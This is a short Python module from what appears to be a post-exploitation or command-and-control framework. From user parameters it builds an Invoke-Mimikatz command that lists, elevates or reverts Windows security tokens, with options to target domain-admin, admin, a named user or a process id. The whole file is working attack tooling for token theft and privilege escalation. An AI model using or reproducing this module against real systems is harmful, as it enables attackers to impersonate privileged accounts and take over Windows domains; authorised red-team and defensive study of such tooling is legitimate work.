from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        list_tokens = params["list"]
        elevate = params["elevate"]
        revert = params["revert"]
        admin = params["admin"]
        domainadmin = params["domainadmin"]
        user = params["user"]
        processid = params["id"]

        script_end = "Invoke-Mimikatz -Command "

        if revert:
            script_end += "'\"token::revert"
        else:
            if list_tokens:
                script_end += "'\"token::list"
            elif elevate:
                script_end += "'\"token::elevate"
            else:
                raise ModuleValidationException(
                    "[!] list, elevate, or revert must be specified!"
                )

            if domainadmin:
                script_end += " /domainadmin"
            elif admin:
                script_end += " /admin"
            elif user.lower() != "":
                script_end += " /user:" + str(user)
            elif processid.lower() != "":
                script_end += " /id:" + str(processid)

        script_end += "\"';"

        return context.finish(script_end)
